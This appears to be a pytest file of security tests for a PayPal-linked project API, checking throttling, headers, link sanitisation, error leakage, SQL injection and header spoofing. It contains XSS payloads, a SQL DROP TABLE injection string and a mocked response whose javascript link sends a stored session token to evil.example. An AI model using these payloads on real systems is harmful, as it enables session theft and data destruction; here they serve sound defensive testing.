"""Phase 8 security checks across the API."""

import json

import pytest

from app.paypal.client import safe_link
from tests.conftest import approve_agreement


def test_sign_in_brute_force_is_throttled(client, project):
    for _ in range(10):
        assert client.post("/api/sessions", json={"access_key": "ppk_wrong_key_guess"}).status_code == 401
    blocked = client.post("/api/sessions", json={"access_key": project["access_keys"]["client"]})
    assert blocked.status_code == 429 and blocked.json()["error"]["code"] == "TOO_MANY_ATTEMPTS"


def test_successful_sign_in_resets_the_counter(client, project):
    for _ in range(5):
        client.post("/api/sessions", json={"access_key": "ppk_wrong"})
    assert client.post("/api/sessions", json={"access_key": project["access_keys"]["client"]}).status_code == 201
    for _ in range(9):
        client.post("/api/sessions", json={"access_key": "ppk_wrong"})
    assert client.post("/api/sessions", json={"access_key": project["access_keys"]["client"]}).status_code == 201


def test_api_security_headers(client, project):
    r = client.get(f"/api/projects/{project['id']}")
    assert r.headers["x-content-type-options"] == "nosniff"
    assert r.headers["x-frame-options"] == "DENY"
    assert r.headers["cache-control"] == "no-store"
    assert r.headers["referrer-policy"] == "no-referrer"


@pytest.mark.parametrize(
    "url,ok",
    [
        ("https://www.sandbox.paypal.com/invoice/p/#INV2-X", True),
        ("javascript:alert(1)", False),
        ("JaVaScRiPt:alert(1)", False),
        ("data:text/html,<script>alert(1)</script>", False),
        ("http://www.sandbox.paypal.com/x", False),
        ("https://x.example/\"onmouseover=alert(1)", False),
        (None, False),
        (42, False),
    ],
)
def test_only_https_links_are_kept(url, ok):
    assert (safe_link(url) is not None) is ok


def test_malicious_paypal_link_is_never_stored(client, project, paypal):
    v = approve_agreement(client, project)
    body = {"milestone_id": v["snapshot"]["terms"]["milestones"][0]["milestone_id"], "amount": "250", "currency": "USD",
            "payee_participant_id": project["participant_ids"]["client"], "idempotency_key": "xss-key-00001"}
    op_id = client.post(f"/api/projects/{project['id']}/payments/requests", json=body).json()["operation"]["id"]
    original = paypal._handle

    def evil(method, path, headers, data):
        status, out = original(method, path, headers, data)
        if method == "POST" and path.endswith("/send"):
            return status, json.dumps({"href": "javascript:fetch('//evil.example?c='+localStorage.getItem('proofpay.sessions.v1'))"}).encode()
        if method == "POST" and path == "/v2/invoicing/invoices":
            inv = json.loads(out)
            inv["detail"]["metadata"]["recipient_view_url"] = "javascript:alert(1)"
            return status, json.dumps(inv).encode()
        return status, out

    paypal._handle = evil
    op = client.post(f"/api/projects/{project['id']}/payments/invoices/{op_id}/submit", json={"confirm": True}).json()
    assert op["state"] == "SENT"
    assert op["recipient_view_url"] is None


def test_errors_never_leak_internals_or_secrets(client, project, paypal):
    # Malformed JSON, wrong types and unknown routes all produce the standard error shape.
    for r in (
        client.post(f"/api/projects/{project['id']}/payments/requests", content=b"{bad", headers={"Content-Type": "application/json"}),
        client.post(f"/api/projects/{project['id']}/payments/requests", json={"amount": 1}),
        client.get("/api/does-not-exist"),
    ):
        assert set(r.json()) == {"error"}
        text = r.text.lower()
        for leak in ("traceback", "sqlite", "test-secret", "a21-token", "select ", "file \""):
            assert leak not in text


def test_sql_metacharacters_are_treated_as_data(client, project):
    evil = "x'; DROP TABLE projects; --"
    for path in (f"/api/projects/{evil}", f"/api/projects/{project['id']}/payments/decisions/{evil}",
                 f"/api/projects/{project['id']}/audit/decisions/{evil}", f"/api/projects/{project['id']}/memories/{evil}"):
        assert client.get(path).status_code == 404
    r = client.post(f"/api/projects/{project['id']}/messages", json={"content": evil})
    assert r.status_code == 201 and r.json()["content"] == evil
    assert client.get(f"/api/projects/{project['id']}").status_code == 200  # table still there


def test_frontend_cannot_choose_identity_by_header(client, project):
    # Role/user-id headers are ignored; only the session token identifies the caller.
    r = client.post(f"/api/projects/{project['id']}/messages", json={"content": "hi"},
                    headers={"X-Role": "client", "X-User-Id": project["participant_ids"]["client"]})
    assert r.json()["role"] == "freelancer"
